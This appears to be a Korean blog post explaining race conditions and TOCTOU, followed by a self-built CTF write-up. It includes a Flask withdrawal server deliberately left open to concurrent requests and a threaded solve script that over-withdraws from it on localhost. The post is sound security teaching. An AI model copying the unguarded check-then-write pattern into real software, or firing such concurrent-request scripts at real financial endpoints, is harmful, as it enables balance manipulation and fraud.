---
title: "[WEB] Race Condition"
date: 2026-10-22 17:36:59 +0900
---

Race Condition 이란?<br>
\- 여러 작업이 동시에 같은 데이터를 건드릴 때 실행되는 순서가 꼬이면서 결과가 틀어진 버그 라고 할 수있다.<br>
이름 그대로 같은 자원을 두고 경주(Race)하는것

혼자 실행하면 멀쩡하지만, 동시에 실행하면 숫자나 상태가 꼬임

TOCTOU<br>
값을 확인한 시점과 실제로 사용한 시점 사이에 틈이 생기면 그 틈 사이에 다른 작업이 끼어들 수 있음

혼자 쓰면 1 ,2, 3 순서로 깔끔하게 끝이나지만 2(검사)와 3(쓰기) 사이의 틈에 다른 요청이 끼어들때 Race conditiondl 터짐

ex) 1만원 출금버튼을 컴퓨터가 이해할때는 3단게로 나눈다<br>
balance = get\_balance()&nbsp; # 1. 읽기<br>
new = balance - 10000: # 2. 계산<br>
set\_balance(new) # 3. 쓰기

한 사람이 해당 코드를 실행하면<br>
\[ 작업 A \] 1. 읽기 \>\> 10000<br>
\[ 작업 A \] 2. 계산 \>\> 0<br>
\[ 작업 A \] 3. 쓰기 \>\> 잔액 0

만약 두 작업이 동시에 해당 코드를 실행한다면<br>
잔액 10000에서 시작<br>
\[ 작업 A \] 1. 읽기 \>\> 10000<br>
\[ 작업 B \] 1. 읽기 \>\> 10000 (아직 쓰기를 하지않았기에 B도 잔액을 10000원으로 읽음)<br>
\[ 작업 A \] 2. 계산 \>\> 0<br>
\[ 작업 B\] 2. 계산 \>\> 0<br>
\[ 작업 A \] 3. 쓰기 \>\> 잔액 0<br>
\[ 작업 B \] 3. 쓰기 \>\>&nbsp; 잔액 0 (B의 작업으로 덮어씀)

작업을 두 번했으나 잔액이 10000원이라는 같은 출발점을 읽어버렸기에 결과적으로 둘 다 출금에 성공해 20000원이 출금되고 잔액이 0원 남는상황이 생김

해당 현상을 TOCTOU(Time Of Check To Time Of Use)라고하며&nbsp; 확인한 시점과 실제로 쓰는 시점 사이에 틈이 생긴다는 뜻이다.

Race Condition 취약점으로 만든 간단한 CTF 문제풀이

간단한 웹 페이지 구축하고 실습을해보았다.<br>
잔액이 10000원인 상태에서 100000원을 출금하라는 문제이다.<br>
race condition 취약점을 이용하여 동시에 출금 요청을 보내 서버가&nbsp; 잔액을 차감하기전에 여러 요청이 동시에 출금 가능 판정을 받도록 만들면 된다.<br>
서버는 출금 요청이 올때마다 현재 잔액읽기 , 출금 가능한지 검사, 잔액 차감 순서로 처리하는데 이 과정에서 time.sleep(RACE\_WINDOW)로 틈이 벌어져있다.<br>
결과적으로 10000원짜리 계좌에서 요청 개수만큼 출금이 성공하고, 누적 출금액이 목표인 100000원을넘으면 서버가 플래그를 돌려준다. 이론상 10번 이상의 요청이 동시에 성공하면 플래그 획득이 가능하다.

**(코드 해석은 주석 참고)**

![잔액과 출금 버튼이 있는 실습 페이지](/assets/images/posts/race-condition/01.png)

{% raw %}
```python
import os
import time
import threading
from flask import Flask, jsonify, render_template

app = Flask(__name__)

FLAG = os.environ.get("FLAG", "FLAG{FLAG}")
RACE_WINDOW = float(os.environ.get("RACE_WINDOW", "0.02")) #환경변수에서 RACE_WINDOW 값을 읽어오되, 없으면 기본값 0.02를 쓰겠다는 뜻 그 값을 float 형태로 바꿔서 변수에 저장 RACE_WINDOW에는 0.02라는 숫자(초단위) 가 들어감

START_BALANCE = 10000 #잔액
WITHDRAW = 10000 #출금 가능금액
GOAL = 100000 #목표 출금 금액

balance = START_BALANCE #10000원 (잔액)
withdrawn_total = 0

reset_lock = threading.Lock()


@app.route("/") #/ 경로에서 index.html 랜더링하는데 이때 잔액, 출금금액, 목표금액 {{}} 형태로 랜더링
def index():
    return render_template("index.html", balance=balance,
                           withdrawn=withdrawn_total, goal=GOAL)


@app.route("/withdraw", methods=["POST"])  #출금 요청
def withdraw():
    global balance, withdrawn_total #함수 밖 전역변수를 직접 수정하겠다는 의미 하나의 전역변수를 공유하기때문에 취약
    current = balance #현재 잔액
    if current >= WITHDRAW: #만약 현재 잔액이 출금액 원보다 크거나 같다면
        time.sleep(RACE_WINDOW) #0.02초 만큼 sleep()   여기서 현재 잔액을 읽고 0.02초 동안 멈춘 후  아래 blance=current - WITHDRAW로 넘어갈때 0.02초 사이에 다른 요청이 온다면 race가 터짐
        balance = current - WITHDRAW #현재 잔액 - 출금 금액
        withdrawn_total += WITHDRAW #누적 출금액 = 10000
        ok = True
    else:
        ok = False

    reached = withdrawn_total >= GOAL # 누적 출금액이 목표가격인 100000원 보다 크거나 같다면 플래그 담은 json 리턴
    return jsonify({  # 해당 json 형태로 리턴
        "success": ok,  #ok는 True or False
        "withdrawn": withdrawn_total, #누적 출금액
        "balance": balance, #잔액
        "flag": FLAG if reached else None, #플래그 뱉기
    })


@app.route("/reset", methods=["POST"]) #reset = 잔액 초기화 요청
def reset():
    global balance, withdrawn_total
    with reset_lock:
        balance = START_BALANCE
        withdrawn_total = 0
    return jsonify({
        "success": True,
        "withdrawn": withdrawn_total,
        "balance": balance,
    })


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", "3000")),
            threaded=True)
```
{% endraw %}

threaded=True 를 넣어 race 가 터지게 구현하였고 요청마다 스레드가 따로 떠서 WITHDRAW가 동시에 돌 수 있다<br>
서버가 요청을 동시에 처리 하기에 race가 가능함

```python
if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", "3000")),
            threaded=True)
```

**\[solve.py\]**<br>
**코드 해석은 주석 참고**

```python
import requests
import threading

BASE = "http://localhost:"
URL = BASE + "/withdraw"
results = []

# 반복 테스트를 위해 잔액 초기화
requests.post(BASE + "/reset")


def go():  #출금 요청을 할 함수 선언
    r = requests.post(URL)
    results.append(r.json()) # 결과는 json 형태로 result 에 저장


# 스레드 10개를 만들어서 동시에 출발
threads = [threading.Thread(target=go) for _ in range(10)]
print(threads)
 # [<Thread(Thread-1 (go), initial)>, <Thread(Thread-2 (go), initial)>, <Thread(Thread-3 (go), initial)>, <Thread(Thread-4 (go), initial)>, <Thread(Thread-5 (go), initial)>, <Thread(Thread-6 (go), initial)>, <Thread(Thread-7 (go), initial)>, <Thread(Thread-8 (go), initial)>, <Thread(Thread-9 (go), initial)>]

for t in threads: #리스트에 하나하나 읽어서 go 함수 실행  10개의 요청이 거의 동시에 출발
    t.start()
    print(t)

for t in threads: #모든 요청이 다 끝날때까지 기다림
    t.join()
    print(t)

# 플래그 찾기
for r in results: #받아온 응답 results 에 flag가 있다면 추
    if r.get("flag"):
        print("FLAG:", r["flag"])
        break
```
